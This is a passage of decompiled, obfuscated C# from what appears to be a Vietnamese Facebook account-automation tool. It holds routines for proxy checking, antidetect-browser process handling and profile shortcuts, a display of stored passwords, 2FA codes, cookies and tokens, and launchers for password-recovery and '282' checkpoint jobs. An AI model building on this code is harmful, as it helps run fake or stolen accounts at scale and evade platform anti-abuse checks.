				Application.DoEvents();
				if (E638E032.smethod_3())
				{
					break;
				}
				if (Convert.ToBoolean(E2353C8F.Rows[num].Cells["cChose"].Value))
				{
					if (F22512AB < int_0)
					{
						Interlocked.Increment(ref F22512AB);
						int CB1D6602 = num++;
						new Thread((ThreadStart)delegate
						{
							method_123(CB1D6602, GClass18.EB2AF72C("Đang kiểm tra..."));
							method_118(CB1D6602);
							Interlocked.Decrement(ref F22512AB);
						}).Start();
					}
					else
					{
						Application.DoEvents();
						Thread.Sleep(200);
					}
				}
				else
				{
					num++;
				}
			}
			int tickCount = Environment.TickCount;
			while (F22512AB > 0 && Environment.TickCount - tickCount <= 30000)
			{
				Application.DoEvents();
				Thread.Sleep(300);
			}
			method_105("stop");
		}).Start();
	}

	private void method_118(int int_3)
	{
		try
		{
			string text = E2353C8F.Rows[int_3].Cells["cProxy"].Value.ToString();
			if (text == "")
			{
				method_123(int_3, GClass18.EB2AF72C("Proxy trô\u0301ng!"));
				return;
			}
			int num = 0;
			if (text.EndsWith("*1"))
			{
				num = 1;
			}
			text = text.Substring(0, text.Length - 2);
			int num2 = 0;
			int num3 = 0;
			string text2 = "";
			bool flag = false;
			for (int i = 0; i < 10; i++)
			{
				text2 = GClass6.smethod_53(text, num);
				if (text2 != "")
				{
					num2++;
					if (num2 == 3)
					{
						flag = true;
						break;
					}
				}
				else
				{
					num3++;
					if (num3 == 3)
					{
						break;
					}
				}
			}
			if (!flag)
			{
				method_123(int_3, "Proxy Die!");
			}
			else
			{
				method_123(int_3, "Proxy Live!");
			}
		}
		catch
		{
			method_123(int_3, "Lỗi!");
		}
	}

	private void C0B48CA2(object sender, EventArgs e)
	{
		FF8E3214("Proxy");
	}

	private void B4140A29(object sender, EventArgs e)
	{
		BF159C3C("cUseragent");
	}

	private void CF347AB7(object sender, EventArgs e)
	{
		BF159C3C("cProxy");
	}

	private string DF0DF2A9()
	{
		string text = DateTime.Now.ToString("yyMMdd") + GClass6.smethod_45(4) + GClass6.smethod_44(5);
		if (GClass21.smethod_0("configGeneral").method_4("typePass") == 0)
		{
			text = GClass21.smethod_0("configGeneral").method_1("txtPass");
		}
		return text.smethod_1(1);
	}

	private void C39EEC99(object sender, EventArgs e)
	{
		FF8E3214("Notes");
	}

	private void metroButton1_Click(object sender, EventArgs e)
	{
		GClass6.KillProcess("chromedriver");
		try
		{
			if (GClass21.smethod_0("configGeneral").method_5("ckbGpmLogin"))
			{
				GClass6.KillProcess("gpmdriver");
				(from process_0 in Process.GetProcessesByName("chrome")
					where process_0.MainModule.FileName.ToLower().Contains("gpmlogin")
					select process_0).ToList().ForEach(delegate(Process process_0)
				{
					process_0.Kill();
				});
			}
			if (GClass21.smethod_0("configGeneral").method_5("ckbGemLogin"))
			{
				GClass6.KillProcess("gemlogindriver");
				(from process_0 in Process.GetProcessesByName("chrome")
					where process_0.MainModule.FileName.ToLower().Contains("gemlogin")
					select process_0).ToList().ForEach(delegate(Process process_0)
				{
					process_0.Kill();
				});
			}
		}
		catch (Exception)
		{
		}
	}

	private void FCA97A32(object sender, EventArgs e)
	{
		if ((e as MouseEventArgs).Button == MouseButtons.Left && Control.ModifierKeys == Keys.Alt)
		{
			GClass21.dictionary_0 = new Dictionary<string, GClass8>();
		}
		else if ((e as MouseEventArgs).Button == MouseButtons.Right && Control.ModifierKeys == Keys.Alt)
		{
			try
			{
				Process.Start(GClass23.smethod_0());
			}
			catch
			{
			}
		}
	}

	private void toolStripMenuItem_12_Click(object sender, EventArgs e)
	{
		FF8E3214("Birthday");
	}

	private void D9149189(object sender, EventArgs e)
	{
		if (!bool_1 || F3B99CA2.SelectedValue == null || !GClass25.smethod_0(F3B99CA2.SelectedValue.ToString()) || (F3B99CA2.SelectedValue.ToString() != "-1" && int_2 == F3B99CA2.SelectedIndex))
		{
			return;
		}
		string text = cbbThuMuc.SelectedValue.ToString();
		string text2 = text;
		if (!(text2 == "-2"))
		{
			if (!(text2 == "999999"))
			{
				BC20B83F(D1327A8C(), F3B99CA2.Text);
			}
			else
			{
				BC20B83F(fChonThuMuc.list_0, F3B99CA2.Text);
			}
		}
		else
		{
			BC20B83F(null, F3B99CA2.Text);
		}
		int_2 = F3B99CA2.SelectedIndex;
	}

	private void EA33C70B(object sender, EventArgs e)
	{
		GClass6.smethod_29(new fCauHinhTaoShortcut());
		if (!fCauHinhTaoShortcut.bool_0)
		{
			return;
		}
		int int_0 = 0;
		int int_1 = GClass21.smethod_0("configGeneral").method_4("nudHideThread", 10);
		E638E032.smethod_4(E0B0C4B5: false);
		new Thread((ThreadStart)delegate
		{
			method_105("start");
			int num = 0;
			while (num < E2353C8F.Rows.Count)
			{
				Application.DoEvents();
				if (E638E032.smethod_3())
				{
					break;
				}
				if (Convert.ToBoolean(E2353C8F.Rows[num].Cells["cChose"].Value))
				{
					if (int_0 < int_1)
					{
						Interlocked.Increment(ref int_0);
						int int_2 = num++;
						new Thread((ThreadStart)delegate
						{
							method_123(int_2, GClass18.EB2AF72C("Đang ta\u0323o Shortcut..."));
							try
							{
								E2353C8F.Rows[int_2].Cells["cId"].Value.ToString();
								string text = E2353C8F.Rows[int_2].Cells["cUid"].Value.ToString();
								string text2 = E2353C8F.Rows[int_2].Cells["cName"].Value.ToString();
								string string_ = ((text2 == "") ? text : (text2 + "_" + text));
								string text3 = GClass21.smethod_3() + "\\" + text;
								if (GClass21.smethod_0("configGeneral").method_5("ckbUsePortable") && Directory.Exists(text3 + "\\Data\\profile"))
								{
									text3 += "\\Data\\profile";
								}
								GClass6.smethod_28(text3);
								bool flag;
								if (!(flag = E9081012(text3, string_)))
								{
									string_ = text;
									flag = E9081012(text3, string_);
								}
								if (!flag)
								{
									method_123(int_2, GClass18.EB2AF72C("Lô\u0303i ta\u0323o Shortcut!"));
								}
								else
								{
									method_123(int_2, GClass18.EB2AF72C("Ta\u0323o Shortcut thành công!"));
								}
							}
							catch
							{
								method_123(int_2, GClass18.EB2AF72C("Lỗi!"));
							}
							Interlocked.Decrement(ref int_0);
						}).Start();
					}
					else
					{
						Application.DoEvents();
						Thread.Sleep(200);
					}
				}
				else
				{
					num++;
				}
			}
			int tickCount = Environment.TickCount;
			while (int_0 > 0 && Environment.TickCount - tickCount <= 30000)
			{
				Application.DoEvents();
				Thread.Sleep(300);
			}
			method_105("stop");
		}).Start();
	}

	private bool E9081012(string string_2, string string_3)
	{
		try
		{
			string_3 = GClass6.smethod_65(string_3);
			if (string_2.StartsWith("profiles\\"))
			{
				string_2 = GClass23.smethod_0() + "\\" + string_2;
			}
			string path = GClass23.smethod_0() + "\\images\\chrome.ico";
			if (!File.Exists(path))
			{
				using FileStream outputStream = new FileStream(path, FileMode.Create);
				B912121A.Icon_1.Save(outputStream);
			}
			if (GClass6.C699A937(string_3, GClass21.smethod_0("configInteractGeneral").method_1("txtPathShortcut"), string_2, path, GClass21.smethod_0("configInteractGeneral").method_1("txtPathChromeOrigin")))
			{
				return true;
			}
		}
		catch
		{
		}
		return false;
	}

	private void AAAD9420(object sender, EventArgs e)
	{
		EC2E5C0C(bool_6: false);
	}

	private void C3BFFB92(object sender, EventArgs e)
	{
		CE2FE606(4);
	}

	private void AF18D139(int C71B23BD = 1)
	{
		try
		{
			for (int i = 0; i < C71B23BD; i++)
			{
				if (E2353C8F.RowCount <= 1)
				{
					continue;
				}
				List<DataGridViewRow> list = new List<DataGridViewRow>();
				foreach (DataGridViewRow item in (IEnumerable)E2353C8F.Rows)
				{
					list.Add(item);
				}
				int num = list.Count;
				while (num > 1)
				{
					num--;
					int index = E638E032.random_0.Next(num + 1);
					DataGridViewRow value = list[index];
					list[index] = list[num];
					list[num] = value;
				}
				E2353C8F.Rows.Clear();
				foreach (DataGridViewRow item2 in list)
				{
					E2353C8F.Rows.Add(item2);
				}
			}
		}
		catch
		{
		}
	}

	public int method_119()
	{
		int result = 0;
		try
		{
			result = Convert.ToInt32(lblCountSelect.Text);
		}
		catch
		{
		}
		return result;
	}

	private bool method_120()
	{
		if (method_119() == 0)
		{
			GClass24.A83252B5("Vui lòng chọn tài khoản muốn sử dụng chức năng này!", 3);
			return false;
		}
		return true;
	}

	private void toolStripMenuItem_14_Click(object sender, EventArgs e)
	{
		GClass6.smethod_29(new fDownloadAvatar());
		if (!fDownloadAvatar.bool_0)
		{
			return;
		}
		string A7896037 = GClass21.smethod_0("configGeneral").method_1("pathFolderAvatar");
		if (!Directory.Exists(A7896037))
		{
			GClass24.A83252B5("Vui lòng kiểm tra lại nơi lưu Avatar!", 2);
			return;
		}
		int B7A8A63A = 0;
		int EDB39807 = GClass21.smethod_0("configGeneral").method_4("nudHideThread", 10);
		E638E032.smethod_4(E0B0C4B5: false);
		new Thread((ThreadStart)delegate
		{
			method_105("start");
			int num = 0;
			while (num < E2353C8F.Rows.Count)
			{
				Application.DoEvents();
				if (E638E032.smethod_3())
				{
					break;
				}
				if (Convert.ToBoolean(E2353C8F.Rows[num].Cells["cChose"].Value))
				{
					if (B7A8A63A < EDB39807)
					{
						Interlocked.Increment(ref B7A8A63A);
						int int_0 = num++;
						new Thread((ThreadStart)delegate
						{
							method_123(int_0, GClass18.EB2AF72C("Đang kiểm tra..."));
							method_121(int_0, A7896037);
							Interlocked.Decrement(ref B7A8A63A);
						}).Start();
					}
					else
					{
						Application.DoEvents();
						Thread.Sleep(200);
					}
				}
				else
				{
					num++;
				}
			}
			int tickCount = Environment.TickCount;
			while (B7A8A63A > 0 && Environment.TickCount - tickCount <= 30000)
			{
				Application.DoEvents();
				Thread.Sleep(300);
			}
			method_105("stop");
		}).Start();
	}

	private void method_121(int int_3, string string_2)
	{
		try
		{
			string text = E2353C8F.Rows[int_3].Cells["cUid"].Value.ToString();
			E2353C8F.Rows[int_3].Cells["cId"].Value.ToString();
			string text2 = method_132(int_3, "cProxy");
			if (text2.EndsWith("*0") || text2.EndsWith("*1"))
			{
				text2 = text2.Substring(0, text2.Length - 2);
			}
			int num = (text2.EndsWith("*1") ? 1 : 0);
			if (!GClass21.smethod_0("configGeneral").method_5("ckbDownAvatarUseProxy"))
			{
				text2 = "";
			}
			string text3 = ADBF772A.smethod_4(text, string_2, text2, num);
			if (text3 != "")
			{
				method_123(int_3, GClass18.EB2AF72C("Tải xuống thành công!"));
			}
			else
			{
				method_123(int_3, GClass18.EB2AF72C("Tải xuống thất bại!"));
			}
		}
		catch (Exception exception_)
		{
			GClass6.smethod_56(null, exception_, "DownloadAvatar");
			method_123(int_3, GClass18.EB2AF72C("Tải xuống thất bại!"));
		}
	}

	private void EA3FB09C(object sender, EventArgs e)
	{
		GClass6.smethod_29(new fTaiKhoanDaXoa());
	}

	private void toolStripMenuItem_15_Click(object sender, EventArgs e)
	{
		int EC90BC32 = 0;
		int int_0 = GClass21.smethod_0("configGeneral").method_4("nudHideThread", 10);
		Thread thread = new Thread((ThreadStart)delegate
		{
			try
			{
				Dictionary<string, string> FB37BF1E = null;
				if (CD035E01.D38A6B2C())
				{
					FB37BF1E = CD035E01.AD00DF2F();
				}
				int num = 0;
				while (num < E2353C8F.Rows.Count)
				{
					if (!Convert.ToBoolean(E2353C8F.Rows[num].Cells["cChose"].Value))
					{
						num++;
					}
					else if (EC90BC32 >= int_0)
					{
						Application.DoEvents();
						Thread.Sleep(200);
					}
					else
					{
						Interlocked.Increment(ref EC90BC32);
						int int_ = num++;
						Thread thread2 = new Thread((ThreadStart)delegate
						{
							method_123(int_, GClass18.EB2AF72C("Đang xo\u0301a Cache Profile..."));
							DAA13018(int_, FB37BF1E);
							Interlocked.Decrement(ref EC90BC32);
						});
						thread2.IsBackground = true;
						thread2.Start();
					}
				}
			}
			catch
			{
			}
		});
		thread.IsBackground = true;
		thread.Start();
		GClass6.DeleteTempFile();
	}

	private void DAA13018(int int_3, Dictionary<string, string> F19F7C21 = null)
	{
		try
		{
			string text = E2353C8F.Rows[int_3].Cells["cUid"].Value.ToString();
			if (text.Trim() == "")
			{
				method_123(int_3, GClass18.EB2AF72C("Chưa tạo profile!"));
				return;
			}
			string text2 = "";
			if (F19F7C21 != null)
			{
				if (F19F7C21.ContainsKey(text))
				{
					text2 = F19F7C21[text];
				}
			}
			else
			{
				text2 = GClass21.smethod_3() + "\\" + text;
			}
			if (!Directory.Exists(text2))
			{
				method_123(int_3, GClass18.EB2AF72C("Chưa tạo profile!"));
				return;
			}
			GClass6.DeleteCacheProfile(text2);
			method_123(int_3, GClass18.EB2AF72C("Xóa Cache Profile thành công!"));
		}
		catch (Exception)
		{
			method_123(int_3, GClass18.EB2AF72C("Xóa Cache Profile thất bại!"));
		}
	}

	private void AEA3EF30(object sender, EventArgs e)
	{
		GClass6.smethod_29(new fTienIchLocTrung());
	}

	private void toolStripMenuItem_17_Click(object sender, EventArgs e)
	{
		try
		{
			Process.Start("chrome.exe", "https://app.minsoftware.vn/web-app/xu-ly-chuoi");
		}
		catch
		{
			Process.Start("https://app.minsoftware.vn/web-app/xu-ly-chuoi");
		}
	}

	private void checkCookieToolStripMenuItem_Click(object sender, EventArgs e)
	{
	}

	private void FFAAD280(object sender, EventArgs e)
	{
		GClass6.smethod_29(new fTienIchCheckImapHotmail());
	}

	private void AB159831(object sender, DataGridViewCellEventArgs e)
	{
		try
		{
			if (e.RowIndex > -1)
			{
				E2353C8F.CurrentRow.Cells["cChose"].Value = !Convert.ToBoolean(E2353C8F.CurrentRow.Cells["cChose"].Value);
				A02EB78D();
			}
		}
		catch
		{
		}
	}

	private void FB165181_Click(object sender, EventArgs e)
	{
		List<string> list = D1327A8C();
		if (list != null && list.Count == 1)
		{
			fEditFile fEditFile2 = new fEditFile(list[0], cbbThuMuc.Text);
			fEditFile2.ShowInTaskbar = false;
			fEditFile2.ShowDialog();
			int selectedIndex = cbbThuMuc.SelectedIndex;
			if (fEditFile2.bool_0)
			{
				AE1EDBBD();
				int_1 = -1;
				cbbThuMuc.SelectedIndex = selectedIndex;
			}
		}
	}

	private void A404FE29(object sender, EventArgs e)
	{
		GClass6.smethod_29(new fTienIchCheckProxy());
	}

	private void method_122(object sender, EventArgs e)
	{
		GClass6.smethod_29(new fNhapCookieTrungGian());
		if (fNhapCookieTrungGian.bool_0)
		{
			method_115(4);
		}
	}

	private void lToolStripMenuItem_Click(object sender, EventArgs e)
	{
		fLocTheoDanhSachUid fLocTheoDanhSachUid2 = new fLocTheoDanhSachUid();
		GClass6.smethod_29(fLocTheoDanhSachUid2);
		if (fLocTheoDanhSachUid2.list_0.Count > 0)
		{
			List<string> e2B = GClass6.FF1E10BB(fLocTheoDanhSachUid2.list_0);
			DataTable f63CAB3F = C68154AC.F933BC34(e2B);
			E2353C8F.Rows.Clear();
			E3A81EBD(f63CAB3F);
			B1A77D35("All");
		}
	}

	private void toolStripMenuItem_1_Click(object sender, EventArgs e)
	{
		GClass6.smethod_29(new fCauHinhTuongTac());
	}

	public void method_123(int int_3, string string_2, int FF823E36 = -1)
	{
		switch (FF823E36)
		{
		case -1:
			GClass22.smethod_3(E2353C8F, int_3, "cStatus", string_2);
			return;
		case 0:
			return;
		}
		int tickCount = Environment.TickCount;
		while (true)
		{
			int num = FF823E36 - (Environment.TickCount - tickCount) / 1000;
			if (num > 0 && !E638E032.smethod_3())
			{
				GClass22.smethod_3(E2353C8F, int_3, "cStatus", string_2.Replace("{time}", num.ToString()));
				GClass6.smethod_47(0.5);
				continue;
			}
			break;
		}
	}

	public void D6AECB1B(int E58AC0A8, string string_2, int FCAC748E, int E29F9831)
	{
		int fF823E = GClass6.F5939B1A(FCAC748E, E29F9831);
		method_123(E58AC0A8, string_2, fF823E);
	}

	public void method_124(int int_3, string string_2)
	{
		GClass22.smethod_3(E2353C8F, int_3, "cInfo", string_2);
		B38A01B0(int_3);
		C68154AC.smethod_9(method_132(int_3, "cId"), "info", string_2);
	}

	public int method_125(int int_3)
	{
		string text = method_132(int_3, "cJob").Trim();
		if (text == "")
		{
			return 0;
		}
		string text2 = DateTime.Now.ToString("dd/MM/yyyy");
		string text3 = text.Split(' ')[0].Trim().Substring(1, 10);
		if (text3 != text2)
		{
			return 0;
		}
		return Convert.ToInt32(text.Split(' ')[1].Trim());
	}

	public void method_126(int C0B58F1F, int D09EE23D)
	{
		int num = method_125(C0B58F1F);
		string string_ = "(" + DateTime.Now.ToString("dd/MM/yyyy") + ") " + (D09EE23D + num);
		A5325FBA(C0B58F1F, "cJob", string_, "job");
	}

	public void method_127(int int_3, string string_2, object object_6, bool bool_6 = true)
	{
		if ((!(string_2 == "cUid") || !(object_6.ToString().Trim() == "")) && (bool_6 || !(object_6.ToString().Trim() == "")))
		{
			GClass22.smethod_3(E2353C8F, int_3, string_2, object_6);
		}
	}

	public void method_128(int int_3, int B613E381, object object_6)
	{
		GClass22.DA9B5C80(E2353C8F, int_3, B613E381, object_6);
	}

	public void method_129(string string_2, string string_3, int int_3, string string_4, string D1A12A22, bool FBA4D99B = true)
	{
		if ((FBA4D99B || !(D1A12A22.ToString().Trim() == "")) && !(D1A12A22 == "-2"))
		{
			GClass22.smethod_3(E2353C8F, int_3, string_4, D1A12A22);
			C68154AC.smethod_9(string_2, string_3, D1A12A22);
		}
	}

	public void A5325FBA(int int_3, string D89AF1AF, string string_2, string string_3, bool bool_6 = true)
	{
		method_129(method_132(int_3, "cId"), string_3, int_3, D89AF1AF, string_2, bool_6);
	}

	public string method_130(int int_3)
	{
		string text = GClass22.smethod_2(E2353C8F, int_3, "cStatus");
		if (text.StartsWith("("))
		{
			return text.Substring(text.IndexOf(')') + 1).Trim();
		}
		return text;
	}

	public string method_131(int int_3)
	{
		return GClass22.smethod_2(E2353C8F, int_3, "cInfo");
	}

	public string method_132(int C33AC51E, string A580CB1A)
	{
		return GClass22.smethod_2(E2353C8F, C33AC51E, A580CB1A);
	}

	public string method_133(int int_3, int int_4)
	{
		return GClass22.smethod_1(E2353C8F, int_3, int_4);
	}

	private void B38A01B0(int int_3 = -1)
	{
		GClass22.smethod_0(E2353C8F, int_3);
	}

	private void method_134(int int_3, int int_4)
	{
		GClass22.BFA62E00(E2353C8F, int_3, int_4);
	}

	private void method_135()
	{
		E2353C8F.Columns["cToken"].Visible = GClass21.smethod_0("configDatagridview").method_5("cToken");
		E2353C8F.Columns["cCookies"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbCookie");
		E2353C8F.Columns["cEmail"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbEmail");
		E2353C8F.Columns["cEmail2"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbEmailFull");
		E2353C8F.Columns["cName"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbTen");
		E2353C8F.Columns["cFriend"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbBanBe");
		E2353C8F.Columns["cGroup"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbNhom");
		E2353C8F.Columns["cPage"].Visible = false;
		E2353C8F.Columns["cPagePro5"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbPagePro5");
		E2353C8F.Columns["cBirthday"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbNgaySinh");
		E2353C8F.Columns["cGender"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbGioiTinh");
		E2353C8F.Columns["cPassword"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbMatKhau");
		E2353C8F.Columns["cPassMail"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbMatKhauMail");
		E2353C8F.Columns["cOAuth2"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbOAuth2");
		E2353C8F.Columns["cFa2"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbMa2FA");
		E2353C8F.Columns["cUseragent"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbUseragent");
		E2353C8F.Columns["cProxy"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbProxy");
		E2353C8F.Columns["cDateCreateAcc"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbNgayTao");
		E2353C8F.Columns["cAvatar"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbAvatar");
		E2353C8F.Columns["cProfile"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbProfile");
		E2353C8F.Columns["cInfo"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbTinhTrang");
		E2353C8F.Columns["cThuMuc"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbThuMuc");
		E2353C8F.Columns["cGhiChu"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbGhiChu");
		E2353C8F.Columns["cFollow"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbFollow");
		E2353C8F.Columns["cInteractEnd"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbInteractEnd");
		E2353C8F.Columns["cMailRecovery"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbMailRecovery");
		E2353C8F.Columns["cPassMailRecovery"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbPassMailRecovery");
		E2353C8F.Columns["cPhone"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbPhone");
		E2353C8F.Columns["cHometown"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbHometown");
		E2353C8F.Columns["cCurrentCity"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbCurrentCity");
		E2353C8F.Columns["cJob"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbJob");
		E2353C8F.Columns["cLocation"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbLocation");
		E2353C8F.Columns["cDating"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbDating");
		E2353C8F.Columns["cAds"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbAds");
		E2353C8F.Columns["cBM"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbBM");
		E2353C8F.Columns["cWallPosts"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbWallPosts");
		E2353C8F.Columns["cFbBlock"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbFbBlock");
		E2353C8F.Columns["cStatus282"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbStatus282");
		E2353C8F.Columns["cKichBan"].Visible = GClass21.smethod_0("configDatagridview").method_5("ckbKichBan");
	}

	private void C63110A9(object sender, EventArgs e)
	{
		GClass6.smethod_29(new fCapNhatDuLieu());
		if (fCapNhatDuLieu.bool_0)
		{
			btnLoadAcc_Click(null, null);
		}
	}

	private void B3B334B1(object sender, DataGridViewCellEventArgs e)
	{
		if (bool_2 && e.ColumnIndex == 0)
		{
			A02EB78D();
		}
	}

	private void D2256E1D(object sender, EventArgs e)
	{
		if (CD035E01.D38A6B2C())
		{
			method_136();
		}
		else
		{
			method_137(GClass21.smethod_3());
		}
	}

	private void method_136()
	{
		GClass6.smethod_29(new fSelectFolder());
		string b5083C8C = fSelectFolder.B5083C8C;
		if (b5083C8C == "")
		{
			return;
		}
		Dictionary<string, string> dictionary = null;
		if (CD035E01.D38A6B2C())
		{
			dictionary = CD035E01.AD00DF2F();
		}
		List<string> list = new List<string>();
		for (int i = 0; i < E2353C8F.Rows.Count; i++)
		{
			try
			{
				if (Convert.ToBoolean(method_132(i, "cChose")))
				{
					string text = method_132(i, "cUid");
					string text2 = dictionary[text];
					list.Add(text2 + "|" + b5083C8C + "\\" + text);
				}
			}
			catch
			{
			}
		}
		if (list.Count > 0)
		{
			GClass6.smethod_29(new fShowProgressBar(list));
			GClass24.A83252B5("Đa\u0303 copy dư\u0303 liê\u0323u xong!");
		}
	}

	private void method_137(string CD2B7936)
	{
		GClass6.smethod_29(new fSelectFolder());
		string b5083C8C = fSelectFolder.B5083C8C;
		if (b5083C8C == "")
		{
			return;
		}
		List<string> list = new List<string>();
		for (int i = 0; i < E2353C8F.Rows.Count; i++)
		{
			try
			{
				if (Convert.ToBoolean(method_132(i, "cChose")))
				{
					string text = method_132(i, "cUid");
					list.Add(CD2B7936 + "\\" + text + "|" + b5083C8C + "\\" + text);
				}
			}
			catch
			{
			}
		}
		if (list.Count > 0)
		{
			GClass6.smethod_29(new fShowProgressBar(list));
			GClass24.A83252B5("Đa\u0303 copy dư\u0303 liê\u0323u xong!");
		}
	}

	private void checkLiveUidToolStripMenuItem_Click(object sender, EventArgs e)
	{
		GClass6.smethod_29(new fTienIchCheckLiveUid());
	}

	private void FFAC09B7_Click(object sender, EventArgs e)
	{
		GClass6.smethod_29(new fMoTrinhDuyet());
	}

	private bool E3BE3D1D(A00DA00E a00DA00E_0)
	{
		if (GClass21.smethod_0("configDebug").method_5("ckbModeDev"))
		{
			new fAutoChrome(a00DA00E_0.Int32_2, a00DA00E_0.B8B6E42B).ShowDialog();
			return true;
		}
		return false;
	}

	private void D035E136(object sender, EventArgs e)
	{
		GClass8 gClass = new GClass8();
		gClass.method_6("OpenBrowser", true);
		method_11(gClass);
	}

	private void method_138(object sender, EventArgs e)
	{
	}

	private void method_139(object sender, EventArgs e)
	{
		try
		{
			GClass6.smethod_29(new fClearBackup());
		}
		catch (Exception ex)
		{
			GClass24.A83252B5(ex.ToString(), 3);
		}
	}

	private void D9190FA0_Click(object sender, EventArgs e)
	{
		GClass6.smethod_29(new fContact());
	}

	private void method_140(object sender, EventArgs e)
	{
		GClass6.smethod_29(new fSelectFolder());
		string b5083C8C = fSelectFolder.B5083C8C;
		if (b5083C8C == "")
		{
			return;
		}
		int num = 0;
		for (int i = 0; i < E2353C8F.Rows.Count; i++)
		{
			try
			{
				if (!Convert.ToBoolean(E2353C8F.Rows[i].Cells["cChose"].Value))
				{
					continue;
				}
				string text = E2353C8F.Rows[i].Cells["cUid"].Value.ToString();
				try
				{
					if (File.Exists(GClass23.smethod_0() + "\\backup\\" + text + "\\" + text + ".txt"))
					{
						File.Copy("backup\\" + text + "\\" + text + ".txt", b5083C8C + "\\" + text + ".txt");
						num++;
					}
				}
				catch
				{
				}
			}
			catch
			{
			}
		}
		GClass24.A83252B5(string.Format(GClass18.EB2AF72C("Copy thành công {0} tệp backup txt!"), num));
	}

	private void D538FAB6_Click(object sender, EventArgs e)
	{
		FF8E3214("PassMail");
	}

	private void A18CC610(object sender, EventArgs e)
	{
		List<string> list = new List<string>();
		for (int i = 0; i < E2353C8F.Rows.Count; i++)
		{
			if (Convert.ToBoolean(method_132(i, "cChose")))
			{
				list.Add(method_132(i, "cUid") + "|" + method_132(i, "cPassword") + "|" + method_132(i, "cFa2") + "|" + method_132(i, "cCookies") + "|" + method_132(i, "cProxy") + "|" + method_132(i, "cName") + "|" + method_132(i, "cGhiChu") + "|" + method_132(i, "cId"));
			}
		}
		new fQuanLyTinNhan(list).ShowDialog();
		btnLoadAcc_Click(null, null);
	}

	private void BC2D0F23(object sender, EventArgs e)
	{
		if (method_120())
		{
			GClass6.smethod_29(new fCauHinhKhoiPhucMatKhau());
			if (fCauHinhKhoiPhucMatKhau.bool_0)
			{
				GClass8 gClass = new GClass8();
				gClass.method_6("RecoverPass", true);
				method_11(gClass);
			}
		}
	}

	private string method_141(string string_2)
	{
		string text = "";
		if (GClass21.smethod_0("configCheckpoint").method_4("typeImage") == 0)
		{
			if (list_2.Contains(string_2 + ".png") || list_2.Contains(string_2 + ".PNG"))
			{
				text = GClass21.smethod_0("configCheckpoint").method_1("txtImage") + "\\" + string_2 + ".png";
			}
			else
			{
				text = GClass21.smethod_0("configCheckpoint").method_1("txtImage").Trim();
				if (list_2.Count == 0)
				{
					list_2 = GClass6.D32638B4(text);
				}
				if (list_2.Count > 0)
				{
					text = list_2[0];
					list_2.RemoveAt(0);
				}
			}
		}
		else
		{
			string text2 = GClass21.smethod_0("configCheckpoint").method_1("txtImageUrl");
			string text3 = GClass23.smethod_0() + "\\photos";
			text = ADBF772A.AB0FB510(text2, text3);
		}
		return text;
	}

	private void method_142(object sender, EventArgs e)
	{
		if (!method_120())
		{
			return;
		}
		GClass6.smethod_29(new fCauHinhCheckPoint("282"));
		if (!fCauHinhCheckPoint.E904B6B8)
		{
			return;
		}
		if (GClass21.smethod_0("configCheckpoint").method_5("ckbImage") && GClass21.smethod_0("configCheckpoint").method_4("typeImage") == 0)
		{
			string text = GClass21.smethod_0("configCheckpoint").method_1("txtImage");
			if (text == "")
			{
				GClass24.A83252B5("Vui lo\u0300ng chọn đường dẫn folder chứa ảnh", 2);
				return;
			}
			list_2 = GClass6.D32638B4(text);
			if (list_2.Count == 0)
			{
				GClass24.A83252B5("Vui lo\u0300ng thêm a\u0309nh!", 2);
				return;
			}
		}
		FB9AF0B1();
	}

	private void method_143()
	{
		dictionary_26 = new Dictionary<string, int>();
		List<string> list = GClass21.smethod_0("configCheckpoint").method_3("txtSdt");
		for (int i = 0; i < list.Count; i++)
		{
			string[] array = list[i].Split('|');
			if (array.Length >= 2 && !dictionary_26.ContainsKey(array[0]))
			{
				dictionary_26.Add(array[0], Convert.ToInt32(array[1]));
			}
		}
	}

	private void D5AC0A24()
	{
		if (dictionary_26 == null)
		{
			return;
		}
		List<string> list = new List<string>();
		foreach (KeyValuePair<string, int> item in dictionary_26)
		{
			list.Add(item.Key + "|" + item.Value);
		}
		GClass21.smethod_0("configCheckpoint").method_6("txtSdt", string.Join("\n", list));
	}

	private string D61FBF2D(A00DA00E a00DA00E_0, string CE9B9C12, string C435E788, int int_3)
	{
		string text = "";
		D182BC38 d182BC = new D182BC38();
		int tickCount = Environment.TickCount;
		while (!(a00DA00E_0?.method_3() ?? false) && Environment.TickCount - tickCount <= int_3 * 1000)
		{
			try
			{
